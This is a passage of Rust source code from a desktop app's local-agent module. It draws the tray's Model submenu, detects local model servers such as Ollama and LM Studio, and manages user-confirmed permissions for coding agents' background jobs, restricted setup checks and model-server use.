    /// Installed, not running, and its maker's app can be opened for a job:
    /// the models it keeps on disk (names only). Empty otherwise.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub disk_models: Vec<String>,
    /// The person said yes to its models for jobs on this computer, in a
    /// native confirm (`allowedServers` only: the chosen model being on it
    /// is not a yes for its other models). Only a server on this computer can be.
    pub allowed: bool,
    /// The context each model got when a job last called it here, in tokens.
    #[serde(skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub context_windows: std::collections::BTreeMap<String, u32>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct LocalChosen {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub server: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub model: Option<String>,
}

/// What the tray draws for L4: the Model submenu. (The Coding Agents
/// submenu is gone since 2026-12-09: there is nothing to tick there.)
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct L4View {
    /// `None`: model.json holds a choice this build can't read.
    pub choice: Option<ModelChoice>,
    /// What Rust last found, at most [`MENU_MODELS`] per server (plus the
    /// chosen one); `None`: it hasn't looked this run.
    pub servers: Option<Vec<Detected>>,
    /// The bundle runs local models.
    pub local_model: bool,
    /// The model servers whose models jobs may use, by the person's own yes
    /// (the tray's way to take it back).
    pub allowed_servers: Vec<String>,
}

impl Default for L4View {
    fn default() -> Self {
        Self {
            choice: Some(ModelChoice::Relay),
            servers: None,
            local_model: false,
            allowed_servers: Vec::new(),
        }
    }
}

/// How long `local_models_list` reuses its last look at this computer's
/// servers when the relay's heartbeat asks (once a minute): detection runs
/// `lsof` and `codesign` and reads the model folders.
pub const LOOK_AGAIN_AFTER: Duration = Duration::from_secs(300);

/// `local_models_list`'s last look at this computer's servers.
#[derive(Debug, Clone)]
pub(super) struct ServersLooked {
    at: std::time::Instant,
    servers: Option<Vec<Detected>>,
    installed: Vec<super::installed::Installed>,
    local_model: bool,
}

/// The Model menu's ids for a server's jobs yes: `jobs:<id>` (a click takes it back).
pub const JOBS_MENU: &str = "jobs:";

/// A server's name for a menu or a confirm: Ollama, LM Studio, or its address.
pub fn server_name(id: &str) -> String {
    match LocalServer::parse(id) {
        Some(s) => s.name().to_string(),
        None => id.to_string(),
    }
}

/// One line of an L4 submenu.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum MenuLine {
    /// A check item; `id` is [`ModelChoice::menu_id`] or a server's jobs yes ([`JOBS_MENU`]).
    Choice { id: String, label: String, checked: bool },
    /// Disabled text.
    Note(String),
    Separator,
}

fn short(s: &str, max: usize) -> String {
    let mut out: String = s.chars().take(max).collect();
    if s.chars().count() > max {
        out.push('…');
    }
    out
}

impl L4View {
    /// Draw the Model submenu only when it offers a choice: the bundle runs
    /// local models and a server on this Mac lists a chat model, or the
    /// choice isn't the relay (the way back to it). Otherwise there's
    /// nothing to pick, and the relay it is.
    pub fn model_shown(&self) -> bool {
        !self.allowed_servers.is_empty()
            || self.choice != Some(ModelChoice::Relay)
            || (self.local_model
                && self
                    .servers
                    .as_deref()
                    .is_some_and(|s| s.iter().any(|d| d.offers() || d.refused.is_some())))
    }

    /// The submenu's own title.
    pub fn model_title(&self) -> String {
        match &self.choice {
            None => "Model: Pick Again".into(),
            Some(ModelChoice::Relay) => "Model: Native Intelligence".into(),
            Some(ModelChoice::Local { model, .. } | ModelChoice::Added { model, .. }) => {
                format!("Model: {}", short(model, TITLE_MODEL_MAX))
            }
        }
    }

    /// Native Intelligence, then each server that lists chat models, with them. The chosen
    /// model is always there, under its server (marked "Not Running" when it
    /// is down); a server with nothing to pick isn't.
    pub fn model_menu(&self) -> Vec<MenuLine> {
        let checked = |c: &ModelChoice| self.choice.as_ref() == Some(c);
        let mut lines = vec![MenuLine::Choice {
            id: ModelChoice::Relay.menu_id(),
            label: "Native Intelligence (Cloud)".into(),
            checked: checked(&ModelChoice::Relay),
        }];
        if self.choice.is_none() {
            lines.push(MenuLine::Note("Saved by a newer Native Intelligence: pick again".into()));
        }
        let chosen = match &self.choice {
            Some(ModelChoice::Local { server, model }) => Some((*server, model.as_str())),
            _ => None,
        };
        if chosen.is_some() && !self.local_model {
            lines.push(MenuLine::Note("This Build Can't Run a Local Model".into()));
        }
        let mut local: Vec<MenuLine> = Vec::new();
        for server in LocalServer::ALL {
            let found = self.servers.as_deref().and_then(|s| s.iter().find(|d| d.server == server));
            let mut models: Vec<&str> = found
                .filter(|d| d.running && self.local_model)
                .map(|d| d.models.iter().map(String::as_str).collect())
                .unwrap_or_default();
            if let Some((_, m)) = chosen.filter(|(s, m)| *s == server && !models.contains(m)) {
                models.insert(0, m);
            }
            // Something answers on its port that isn't used: say why.
            let refused = found.and_then(|d| d.refused).filter(|_| self.local_model);
            if models.is_empty() {
                if let Some(note) = refused {
                    local.push(MenuLine::Note(format!("{}: Not Used ({note})", server.name())));
                }
                continue;
            }
            local.push(MenuLine::Note(match (refused, found.is_some_and(|d| !d.running)) {
                (Some(note), _) => format!("{}: Not Used ({note})", server.name()),
                (None, true) => format!("{}: Not Running", server.name()),
                (None, false) => format!("{} on This Mac", server.name()),
            }));
            for m in models {
                let c = ModelChoice::Local {
                    server,
                    model: m.to_string(),
                };
                local.push(MenuLine::Choice {
                    id: c.menu_id(),
                    label: short(m, 60),
                    checked: checked(&c),
                });
            }
        }
        // A model on a server the person added in Settings: shown, chosen there (its yes was given here).
        if let Some(c @ ModelChoice::Added { url, model }) = &self.choice {
            local.push(MenuLine::Note(format!("{} (Added by You)", short(url, 60))));
            local.push(MenuLine::Choice {
                id: c.menu_id(),
                label: short(model, 60),
                checked: true,
            });
        }
        if !local.is_empty() {
            lines.push(MenuLine::Separator);
            lines.extend(local);
        }
        // The servers whose models jobs may use, by the person's yes: unchecking takes it back.
        if !self.allowed_servers.is_empty() {
            lines.push(MenuLine::Separator);
            lines.push(MenuLine::Note("Background Jobs May Use".into()));
            for id in &self.allowed_servers {
                lines.push(MenuLine::Choice {
                    id: format!("{JOBS_MENU}{id}"),
                    label: short(&server_name(id), 60),
                    checked: true,
                });
            }
        }
        lines
    }
}

/// What the command handler needs from the actor before a start or resume.
pub(super) struct Precheck {
    /// The job runs (or is starting): the start is a no-op, the resume an
    /// error, and nothing is checked.
    live: bool,
    choice: Result<ModelChoice, String>,
    /// Rust has a record of the job, and of its worker if it has one.
    exists: bool,
    recorded: Option<String>,
    /// The model and effort the job was started on (721), as recorded.
    recorded_choice: (Option<String>, Option<String>),
    /// The job's session as this Mac recorded it.
    session: Option<String>,
    /// The ids the person said yes to for background jobs (phase 5).
    background_agents: Vec<String>,
    /// The job Rust has a record of is a background job.
    recorded_background: bool,
    detect: Detector,
}

/// The actor's part (`Cmd::Workers`).
pub(super) enum Cmd {
    #[cfg(test)]
    View {
        reply: oneshot::Sender<L4View>,
    },
    /// The choice, for `local_agent_status`.
    Choice {
        reply: oneshot::Sender<Result<ModelChoice, String>>,
    },
    /// The tray's Model menu.
    Set {
        choice: ModelChoice,
        reply: Reply<()>,
    },
    /// What a start may name, for `local_agent_status`.
    Offered {
        reply: oneshot::Sender<Vec<WorkerOffer>>,
    },
    /// The watcher looked.
    Found(Found),
    /// The watcher read the bundle's registry, before its first look (the
    /// tray names the allowed workers by it).
    Registry(Option<Registry>),
    /// A start looked at the servers.
    Servers(Vec<Detected>),
    /// `local_models_list` looked at the servers: kept for the tray only when
    /// something looked already (a list never makes the Model menu appear).
    ServersSeen(Vec<Detected>),
    /// [`watch`]: look now? Local agents are on.
    Watching {
        reply: oneshot::Sender<bool>,
    },
    Precheck {
        job_id: Option<String>,
        reply: oneshot::Sender<Precheck>,
    },
    /// The handler's checked run for `job_id`'s launch.
    Checked {
        job_id: String,
        run: RunSpec,
    },
    /// `local_models_list`: what Rust holds, before the added servers are asked.
    Local {
        reply: oneshot::Sender<LocalHeld>,
    },
    /// `local_models_request_change`: put its native confirm up (one at a time).
    AskLocalModel {
        prompt: super::prompts::NativePrompt,
        reply: Reply<(oneshot::Receiver<bool>, Duration)>,
    },
    /// Its confirm is down (answered, timed out, or the request dropped).
    LocalModelAsked,
    /// `local_models_request_change`, after the person's yes on this computer.
    Change {
        change: Change,
        reply: Reply<()>,
    },
    /// `local_agent_status`'s `backgroundAgents` (phase 5).
    BackgroundAgents {
        reply: oneshot::Sender<Vec<String>>,
    },
    /// `local_agent_background_request { allow: true }` begins: one at a
    /// time, local agents on, an agent that may run background jobs. `None`:
    /// the yes is there already; else the take-backs counted so far (the yes
    /// is kept only if none comes), its label, and (tests) the checks' stand-in.
    SetupBegin {
        worker: String,
        reply: Reply<Option<SetupBegun>>,
    },
    /// Setup `token` is over, whatever became of it; `declined`: the person
    /// said no (or didn't answer), so its agent isn't asked about again for
    /// a while.
    SetupEnd {
        token: u64,
        worker: String,
        declined: bool,
    },
    /// Put the background-jobs confirm up for setup `token`'s agent, `label`.
    AskBackground {
        token: u64,
        label: String,
        reply: Reply<(oneshot::Receiver<bool>, Duration)>,
    },
    /// Setup `token` passed every step: keep the yes, unless a yes was taken
    /// back since it began (`since`) or local agents were switched off.
    BackgroundAnswer {
        token: u64,
        worker: String,
        since: u64,
        reply: Reply<bool>,
    },
    /// Take every yes for the agent back (Settings' remove): no confirm.
    BackgroundOff {
        worker: String,
        reply: Reply<()>,
    },
    /// A setup check's run ([`super::setup`]): its folders, fence markers and
    /// environment, made by the actor as for a background job's launch.
    ProbePrepare {
        token: u64,
        worker: Worker,
        bin: String,
        probe: super::setup::Probe,
        launch: LaunchConfig,
        reply: Reply<super::setup::ProbeRun>,
    },
    /// Its adapter's process (group) started: `pid`, to end it with Local
    /// Agents, its agent's removal or the app.
    ProbeStarted { job_id: String, pid: Option<u32> },
    /// Its adapter exited (or never got going): sweep its fence, return its
    /// logins, and remove what was made for it. The answer: why the actor
    /// stopped it, if it did.
    ProbeDone {
        job_id: String,
        logins: super::fence::LoginReturn,
        reply: oneshot::Sender<Option<String>>,
    },
}

/// What [`Cmd::Local`] answers.
pub(super) struct LocalHeld {
    choice: Result<ModelChoice, String>,
    servers: Option<Vec<Detected>>,
    added: Vec<super::servers::AddedServer>,
    local_model: bool,
    /// model.json's `allowedServers`.
    allowed_servers: Vec<String>,
}

/// A change the person said yes to, natively.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Change {
    /// Keep this server (added by address), and maybe use one of its models.
    Add { server: super::servers::AddedServer, model: Option<String> },
    /// A model on a fixed-port server Rust found ([`ModelChoice::Local`]).
    Local { server: LocalServer, model: String },
    /// Back to Native Intelligence's models.
    Relay,
    /// Let jobs use `id`'s models (`allowed`), or no longer: `ollama`,
    /// `lmstudio`, or an added server's URL.
    AllowServer { id: String, allowed: bool },
}

impl Actor {
    pub(super) fn on_workers(&mut self, cmd: Cmd) {
        match cmd {
            #[cfg(test)]
            Cmd::View { reply } => {
                let _ = reply.send(self.l4.view.clone());
            }
            Cmd::Choice { reply } => {
                let _ = reply.send(self.l4.choice());
            }
            Cmd::Set { choice, reply } => {
                let _ = reply.send(self.set_model(choice));
            }
            Cmd::Offered { reply } => {
                let _ = reply.send(self.l4.offered());
            }
            Cmd::Registry(registry) => {
                if !self.l4.looked {
                    self.l4.found.registry = registry;
                    self.l4.refresh_view();
                }
            }
            Cmd::Found(found) => {
                self.log_servers(found.servers.as_deref());
                self.l4.found = found;
                self.l4.looked = true;
                self.l4.refresh_view();
            }
            Cmd::Servers(servers) => {
                self.log_servers(Some(&servers));
                self.l4.found.servers = Some(servers);
                self.l4.looked = true;
                self.l4.refresh_view();
            }
            Cmd::ServersSeen(servers) => {
                if self.l4.looked {
                    self.log_servers(Some(&servers));
                    self.l4.found.servers = Some(servers);
                    self.l4.refresh_view();
                }
            }
            Cmd::Watching { reply } => {
                // Whenever local agents are on (2026-12-09): an installed
                // coding agent is available with no folder shared and no yes
                // yet, so Settings can offer its setup.
                let _ = reply.send(self.enabled && !self.closing && !self.state.off);
            }
            Cmd::Precheck { job_id, reply } => {
                let job = job_id.as_deref().and_then(|id| self.state.job(id));
                let live = job_id
                    .as_deref()
                    .is_some_and(|id| self.live.contains_key(id) || self.preparing.contains_key(id));
                if let Some(id) = &job_id {
                    // Only this check's result may reach the launch.
                    self.l4.checked.remove(id);
                }
                let _ = reply.send(Precheck {
                    live,
                    choice: self.l4.choice(),
                    exists: job.is_some(),
                    recorded: job.and_then(|j| j.worker.clone()),
                    recorded_choice: (job.and_then(|j| j.worker_model.clone()), job.and_then(|j| j.worker_effort.clone())),
                    session: job.and_then(|j| j.session_id.clone()),
                    background_agents: self.l4.stored.background_agents.clone(),
                    recorded_background: job.is_some_and(|j| j.background),
                    detect: self.l4.detect.clone(),
                });
            }
            Cmd::Checked { job_id, run } => {
                self.l4.checked.insert(job_id, run);
            }
            Cmd::Local { reply } => {
                let _ = reply.send(LocalHeld {
                    choice: self.l4.choice(),
                    servers: self.l4.looked.then(|| self.l4.found.servers.clone()).flatten(),
                    added: self.l4.stored.added(),
                    local_model: self.l4.found.caps.local_model,
                    allowed_servers: self.l4.stored.allowed_servers.clone(),
                });
            }
            Cmd::Change { change, reply } => {
                let _ = reply.send(self.change_model(change));
            }
            Cmd::AskLocalModel { prompt, reply } => {
                let _ = reply.send(self.ask_local_model(prompt));
            }
            Cmd::LocalModelAsked => {
                self.l4.asking_local_model = false;
            }
            Cmd::BackgroundAgents { reply } => {
                let _ = reply.send(self.l4.background_agents());
            }
            Cmd::SetupBegin { worker, reply } => {
                let _ = reply.send(self.setup_begin(&worker));
            }
            Cmd::SetupEnd { token, worker, declined } => {
                if self.l4.setup.as_ref().is_some_and(|s| s.token == token) {
                    self.l4.setup = None;
                }
                if declined {
                    self.l4.refused_background.insert(worker, std::time::Instant::now());
                }
            }
            Cmd::AskBackground { token, label, reply } => {
                let _ = reply.send(self.ask_background(token, &label));
            }
            Cmd::BackgroundAnswer { token, worker, since, reply } => {
                let _ = reply.send(self.background_answer(token, &worker, since));
            }
            Cmd::BackgroundOff { worker, reply } => {
                let _ = reply.send(self.background_off(&worker));
            }
            Cmd::ProbePrepare {
                token,
                worker,
                bin,
                probe,
                launch,
                reply,
            } => {
                let _ = reply.send(self.probe_prepare(token, worker, bin, probe, &launch));
            }
            Cmd::ProbeStarted { job_id, pid } => self.probe_started(&job_id, pid),
            Cmd::ProbeDone { job_id, logins, reply } => {
                let _ = reply.send(self.probe_done(&job_id, &logins));
            }
        }
    }

    /// [`Cmd::SetupBegin`]: one setup at a time, for an agent whose registry
    /// entry runs background jobs, on a
    /// bundle that runs workers, with local agents on.
    fn setup_begin(&mut self, worker: &str) -> Result<Option<SetupBegun>, String> {
        if !self.enabled {
            return Err("unavailable in this build".into());
        }
        check_worker_id(worker)?;
        if self.state.off {
            return Err(LOCAL_AGENTS_OFF.into());
        }
        let label = self.l4.background_eligible(worker)?;
        if self.l4.stored.background(worker) {
            return Ok(None);
        }
        if self.l4.setup.is_some() {
            return Err(ANOTHER_SETUP.into());
        }
        // A no holds for a while: a page can't put the confirm straight back up.
        let backoff = self.timing.worker_backoff;
        self.l4.refused_background.retain(|_, at| at.elapsed() < backoff);
        if let Some(at) = self.l4.refused_background.get(worker) {
            return Err(setup_backed_off(&label, backoff.saturating_sub(at.elapsed())));
        }
        // Its checks count toward the hour's cap on launches (counted at the yes).
        let id = setup_run_id(worker)?;
        self.check_starts(&id, super::starts::now_ms())?;
        self.l4.setup_seq += 1;
        let token = self.l4.setup_seq;
        self.l4.setup = Some(SetupUnderWay {
            token,
            worker: worker.to_string(),
            id,
        });
        Ok(Some(SetupBegun {
            token,
            since: self.l4.revoked,
            label,
            fake: self.l4.fake_probe.clone(),
        }))
    }

    /// Setup `token` is the one under way, with local agents on; else the
    /// sentence why not.
    fn setup_current(&self, token: u64) -> Result<&SetupUnderWay, String> {
        if self.closing || self.state.off {
            return Err(LOCAL_AGENTS_OFF.into());
        }
        self.l4.setup.as_ref().filter(|s| s.token == token).ok_or_else(|| ANOTHER_SETUP.into())
    }

    /// A setup check's run ([`super::setup`]): made as a background job's
    /// launch is, under an id of its own (`setup-<uuid>`) that no job has.
    fn probe_prepare(
        &mut self,
        token: u64,
        worker: Worker,
        bin: String,
        probe: super::setup::Probe,
        launch: &LaunchConfig,
    ) -> Result<super::setup::ProbeRun, String> {
        let setup = self.setup_current(token)?;
        if setup.worker != worker.id {
            return Err(ANOTHER_SETUP.into());
        }
        if probe == super::setup::Probe::SignIn {
            // The first process after the yes: the setup counts as a launch.
            let id = setup.id.clone();
            let now = super::starts::now_ms();
            self.check_starts(&id, now)?;
            self.count_start(&id, now);
        }
        let job_id = setup_run_id(&worker.id)?;
        let made = self.probe_files(&job_id, worker.clone(), bin, probe, launch);
        match made {
            Ok(mut run) => {
                let (stop, stopped) = tokio::sync::watch::channel(None);
                run.stop = Some(stopped);
                self.l4.checks.insert(
                    job_id,
                    CheckLive {
                        worker: worker.id,
                        pid: None,
                        stopped: None,
                        stop,
                    },
                );
                Ok(run)
            }
            Err(e) => {
                self.probe_cleanup(&job_id);
                Err(e)
            }
        }
    }

    /// [`Cmd::ProbeStarted`]: its process group, to end; at once if it was
    /// stopped before it started.
    fn probe_started(&mut self, job_id: &str, pid: Option<u32>) {
        if let Some(check) = self.l4.checks.get_mut(job_id) {
            check.pid = pid;
            if check.stopped.is_some() {
                check.kill();
            }
        }
    }

    /// End the running setup checks of `worker` (every agent's: `None`):
    /// their process groups killed at once, and their setup told `why`.
    pub(super) fn stop_checks(&mut self, worker: Option<&str>, why: &str) {
        for (id, check) in self.l4.checks.iter_mut() {
            if worker.is_some_and(|w| w != check.worker) || check.stopped.is_some() {
                continue;
            }
            crate::log_to_file(&format!("[local-agent:{id}] stopping its setup check: {why}"));
            check.stopped = Some(why.to_string());
            let _ = check.stop.send(Some(why.to_string()));
            check.kill();
        }
    }

    fn probe_files(
        &mut self,
        job_id: &str,
        worker: Worker,
        bin: String,
        probe: super::setup::Probe,
        launch: &LaunchConfig,
    ) -> Result<super::setup::ProbeRun, String> {
        super::fence::make_markers(&self.paths.fence_dir(), job_id)
            .map_err(|e| format!("can't make its fence markers: {e}"))?;
        let (program, entry, cwd, mut env) = self.probe_env(job_id, worker, bin, launch)?;
        let logins = super::fence::LoginReturn {
            program: program.clone(),
            args: vec![entry.clone().into_os_string(), "--return-logins".into()],
            cwd: cwd.clone(),
            env: env.clone(),
        };
        env.push(("LOCAL_AGENT_CHECK".into(), probe.env().into()));
        Ok(super::setup::ProbeRun {
            job_id: job_id.to_string(),
            program,
            args: vec![entry.into_os_string()],
            cwd,
            env,
            logins,
            stop: None,
        })
    }

    /// A setup check's launch (also its logins' return after a crash,
    /// [`Actor::return_setup_logins`]): an empty scratch folder, read mode,
    /// restricted, its own job folders. The program, the adapter's entry,
    /// the cwd and the environment (without `LOCAL_AGENT_CHECK`).
    fn probe_env(
        &mut self,
        job_id: &str,
        worker: Worker,
        bin: String,
        launch: &LaunchConfig,
    ) -> Result<(PathBuf, PathBuf, PathBuf, Vec<(String, String)>), String> {
        let fence_dir = self.paths.fence_dir();
        let folder = self.make_scratch(job_id)?;
        let dir = self.paths.job_dir(job_id);
        super::create_private_dir(&dir).map_err(|e| format!("can't create its folder: {e}"))?;
        let tmp = self.paths.job_tmp(job_id);
        super::create_private_dir(&tmp).map_err(|e| format!("can't create its temp folder: {e}"))?;
        let tmp = super::canonical_or(tmp);
        let tmp = tmp.to_str().ok_or("its temp folder's path is not valid UTF-8")?;
        // Both checks run restricted: only an agent whose entry runs
        // background jobs gets here (`background_eligible`).
        let run = RunSpec {
            model: ModelChoice::Relay,
            local: None,
            worker: Some(WorkerRun {
                adapter: WorkerFiles::for_launch(launch).adapter,
                worker,
                bin,
                fence_dir: fence_dir.to_str().ok_or("the fence folder's path is not valid UTF-8")?.to_string(),
                closed_ports: self.closed_ports(),
                tools_file: None,
                model: None,
                effort: None,
                restricted: true,
            }),
        };
        let env = super::config::launcher_env(
            launch,
            super::LaunchEnv {
                job_id,
                folder: &folder,
                mode: "read",
                tmpdir: tmp,
                model_token: None,
                extra_read: None,
                run: Some(&run),
            },
        );
        Ok((launch.node.clone(), run.entry(launch), dir, env))
    }

    /// [`Cmd::ProbeDone`]: the check's run ended as a job's does (the fence
    /// swept, then its logins returned), and what was made for it goes.
    fn probe_done(&mut self, job_id: &str, logins: &super::fence::LoginReturn) -> Option<String> {
        let stopped = self.l4.checks.remove(job_id).and_then(|c| c.stopped);
        if !job_id.starts_with("setup-") || !super::is_safe_id(job_id) {
            return stopped;
        }
        super::fence::end_of_run(&self.fence, &self.paths.fence_dir(), job_id, Some(logins));
        self.probe_cleanup(job_id);
        stopped
    }

    /// A setup check the last run of the app left (it quit or crashed while
    /// one ran; [`super::Actor::sweep_fences_at_start`]), its fence swept
    /// clean: its logins go back as at its end, with this launch config,
    /// and what was made for it goes. Its agent comes from its id.
    pub(super) fn return_setup_logins(&mut self, job_id: &str, launch: &LaunchConfig) {
        let back = setup_run_worker(job_id)
            .ok_or_else(|| "its id doesn't name its coding agent".to_string())
            .and_then(|worker| login_run_for(launch, worker))
            .and_then(|run| self.probe_env(job_id, run.worker, run.bin, launch));
        match back {
            Ok((program, entry, cwd, env)) => {
                let logins = super::fence::LoginReturn {
                    program,
                    args: vec![entry.into_os_string(), "--return-logins".into()],
                    cwd,
                    env,
                };
                super::fence::end_of_run(&self.fence, &self.paths.fence_dir(), job_id, Some(&logins));
            }
            Err(e) => crate::log_to_file(&format!(
                "[local-agent:{job_id}] a setup check's coding agent login can't be returned: {e}"
            )),
        }
        self.probe_cleanup(job_id);
    }

    pub(super) fn probe_cleanup(&mut self, job_id: &str) {
        super::fence::remove_markers(&self.paths.fence_dir(), job_id);
        self.remove_scratch(job_id);
        for dir in [self.paths.job_dir(job_id), self.paths.job_tmp(job_id)] {
            match std::fs::remove_dir_all(&dir) {
                Err(e) if e.kind() != std::io::ErrorKind::NotFound => {
                    crate::log_to_file(&format!("[local-agent:{job_id}] {}: {e}", dir.display()));
                }
                _ => {}
            }
        }
    }

    /// Put up the background-jobs confirm for the agent called `label`
    /// ([`super::prompts::background_prompt`]), through the same seam as a
    /// worker's launch confirm ([`super::Host::ask`]), during a setup
    /// ([`Actor::setup_begin`]) only.
    fn ask_background(&mut self, token: u64, label: &str) -> Result<(oneshot::Receiver<bool>, Duration), String> {
        self.setup_current(token)?;
        let wait = self.timing.worker_confirm;
        let prompt = super::prompts::background_prompt(label, wait);
        crate::log_to_file(&format!("[local-agent] asking: {}", prompt.title));
        let (tx, rx) = oneshot::channel();
        self.host.ask(&prompt, wait, tx);
        Ok((rx, wait))
    }

    /// Put up `local_models_request_change`'s confirm, through the same seam
    /// as every confirm here ([`super::Host::ask`]: "Not now" is the default
    /// button, and no answer is a no). Never two at once; never in a build
    /// whose local agent is off (on Windows nothing could be changed).
    fn ask_local_model(&mut self, prompt: super::prompts::NativePrompt) -> Result<(oneshot::Receiver<bool>, Duration), String> {
        if !self.enabled {
            return Err("unavailable in this build".into());
        }
        if self.l4.asking_local_model {
            return Err(ANOTHER_LOCAL_MODEL_ASK.into());
        }
        let wait = self.timing.worker_confirm;
        crate::log_to_file(&format!("[local-agent] asking: {}", prompt.title));
        let (tx, rx) = oneshot::channel();
        self.l4.asking_local_model = true;
        self.host.ask(&prompt, wait, tx);
        Ok((rx, wait))
    }

    /// A setup passed every step: keep the yes, unless a yes was taken back
    /// since it began (`since`: the agent removed, or Local Agents switched
    /// off, meanwhile) or the agent is no longer eligible.
    fn background_answer(&mut self, token: u64, worker: &str, since: u64) -> Result<bool, String> {
        if self.l4.revoked != since || self.setup_current(token).is_err() {
            crate::log_to_file(&format!("[local-agent] background jobs on {worker}: taken back during its setup, not kept"));
            return Ok(false);
        }
        self.l4.background_eligible(worker)?;
        if self.l4.stored.background(worker) {
            return Ok(true);
        }
        let mut stored = self.l4.stored.clone();
        stored.background_agents.retain(|w| w != worker);
        stored.background_agents.push(worker.to_string());
        self.save_l4(stored)?;
        crate::log_to_file(&format!("[local-agent] background jobs may run on {worker} on this computer"));
        Ok(true)
    }

    /// Settings › Model providers' remove: every yes for `worker` taken
    /// back (its folders and its background yes), with no confirm, for any
    /// id of the right shape (taking a yes back is never refused). Every job
    /// of it stops (or parks), and a start of it still being prepared is
    /// stopped too. Off holds for this run even when it can't be saved.
    fn background_off(&mut self, worker: &str) -> Result<(), String> {
        if !self.enabled {
            return Err("unavailable in this build".into());
        }
        check_worker_id(worker)?;
        self.forget_yeses(Some(worker));
        self.stop_checks(Some(worker), &format!("{worker} was removed on this computer"));
        self.stop_jobs_where(&format!("{worker} was removed on this computer"), |j| {
            j.worker.as_deref() == Some(worker)
        });
        for p in self.preparing.values_mut() {
            if p.worker.as_ref().is_some_and(|w| w.id == worker) {
                p.stopped = true;
            }
        }
        Ok(())
    }

    /// Every yes for `worker` (all agents': `None`) forgotten: its folders'
    /// and its background yes. A setup under way keeps nothing. Held in
    /// memory even when it can't be saved (a full disk): never left on
    /// against the person.
    pub(super) fn forget_yeses(&mut self, worker: Option<&str>) {
        self.l4.revoked += 1;
        let mut stored = self.l4.stored.clone();
        match worker {
            Some(id) => stored.forget(id),
            None => {
                stored.worker_folders.clear();
                stored.background_agents.clear();
            }
        }
        if stored == self.l4.stored {
            return;
        }
        let who = worker.unwrap_or("every coding agent");
        if let Err(e) = self.save_l4(stored.clone()) {
            crate::log_to_file(&format!(
                "[local-agent] {who}'s yeses are taken back for now, but that couldn't be saved ({e})"
            ));
            self.l4.stored = stored;
            self.l4.refresh_view();
        }
        crate::log_to_file(&format!("[local-agent] {who}: its yeses on this computer are taken back"));
    }

    /// A background job's worker may run now (phase 5): its yes holds.
    pub(super) fn background_allowed(&self, worker: &str) -> bool {
        self.l4.stored.background(worker)
    }

    /// How many times a yes was taken back this run ([`Actor::forget_yeses`]).
    pub(super) fn yeses_taken_back(&self) -> u64 {
        self.l4.revoked
    }

    /// Any coding agent holds a background yes (phase 5).
    pub(super) fn has_background_yes(&self) -> bool {
        !self.l4.stored.background_agents.is_empty()
    }

    /// A change from Settings, after the person's yes in the native confirm
    /// (`local_models_request_change`). An added server is kept (at most
    /// [`super::servers::MAX_ADDED`]); a model is chosen as the tray chooses
    /// one ([`Actor::set_model`]'s rules: a bundle that runs local models,
    /// and a switch off the relay stops the jobs still on it).
    fn change_model(&mut self, change: Change) -> Result<(), String> {
        if !self.enabled {
            return Err("unavailable in this build".into());
        }
        match change {
            Change::AllowServer { id, allowed } => self.allow_server(&id, allowed),
            Change::Relay => self.set_model(ModelChoice::Relay),
            Change::Local { server, model } => self.set_model(ModelChoice::Local { server, model }),
            Change::Add { server, model } => {
                if model.is_some() && !self.l4.found.caps.local_model {
                    return Err(NO_LOCAL_SUPPORT.into());
                }
                let mut stored = self.l4.stored.clone();
                if !stored.added().iter().any(|s| s.url == server.url) {
                    if stored.added().len() >= super::servers::MAX_ADDED {
                        return Err(format!("at most {} servers can be added", super::servers::MAX_ADDED));
                    }
                    stored.servers.push(serde_json::to_value(&server).map_err(|e| e.to_string())?);
                }
                let Some(model) = model else {
                    self.save_l4(stored)?;
                    crate::log_to_file(&format!("[local-agent] model server added by the person: {}", server.url));
                    return Ok(());
                };
                check_model_id(&model)?;
                let choice = ModelChoice::Added { url: server.url.clone(), model };
                let was = self.l4.choice();
                stored.model = choice.to_stored();
                self.save_l4(stored)?;
                crate::log_to_file(&format!(
                    "[local-agent] this computer's local agents now use {}, from their next launch",
                    choice.label()
                ));
                if was.map_or(true, |w| w.is_relay()) {
                    self.stop_jobs_where("this computer switched to a local model", leaves_on_local_model);
                }
                Ok(())
            }
        }
    }

    /// A model server's yes for jobs, kept or taken back. Taking it back is
    /// never refused and holds for this run even when it can't be saved.
    /// The chosen model is not touched: it keeps its own yes (its server's
    /// other models no longer go to jobs).
    pub(super) fn allow_server(&mut self, id: &str, allowed: bool) -> Result<(), String> {
        if !self.enabled {
            return Err("unavailable in this build".into());
        }
        if id.is_empty() || id.len() > 200 {
            return Err("that isn't a model server".into());
        }
        let mut stored = self.l4.stored.clone();
        stored.allowed_servers.retain(|s| s != id);
        if allowed {
            stored.allowed_servers.push(id.to_string());
        }
        if stored == self.l4.stored {
            return Ok(());
        }
        if let Err(e) = self.save_l4(stored.clone()) {
            if allowed {
                return Err(e);
            }
            crate::log_to_file(&format!("[local-agent] jobs no longer use {id} for now, but that couldn't be saved ({e})"));
            self.l4.stored = stored;
            self.l4.refresh_view();
        }
        crate::log_to_file(&format!(
            "[local-agent] jobs {} the models of {id} on this computer",
            if allowed { "may use" } else { "no longer use" }
        ));
        Ok(())
    }

    /// Read model.json (part of [`Actor::load`]).
    pub(super) fn load_l4(&mut self) {
        self.l4.stored = Stored::load(&self.paths.root.join(STORE_FILE));
        self.l4.refresh_view();
    }

    pub(super) fn l4_view(&self) -> L4View {
        self.l4.view.clone()
    }

    /// Record `session_id` for `job_id`? Not for a worker job unless it is a
    /// worker session ([`is_worker_session`]): only such an id is ever sent
    /// back to a worker's adapter.
    pub(super) fn accepts_session(&self, job_id: &str, session_id: &str) -> bool {
        let worker = self.state.job(job_id).is_some_and(|j| j.worker.is_some());
        if worker && !is_worker_session(session_id) {
            crate::log_to_file(&format!(
                "[local-agent:{job_id}] ignoring a worker session id outside [A-Za-z0-9._:-] (1 to 256)"
            ));
            return false;
        }
        true
    }

    /// The person said yes to `worker` in the folder shared as `grant_path`
    /// ([`starts`](super::starts)), and that is still that folder: its
    /// realpath now is the grant's path (a folder replaced by a link to
    /// somewhere else isn't).
    pub(super) fn worker_remembered(&self, worker: &str, grant_path: &str) -> bool {
        yes_folder(grant_path).is_some_and(|f| self.l4.stored.remembers(worker, &f))
    }

    /// Remember the person's yes to `worker` in the folder shared as
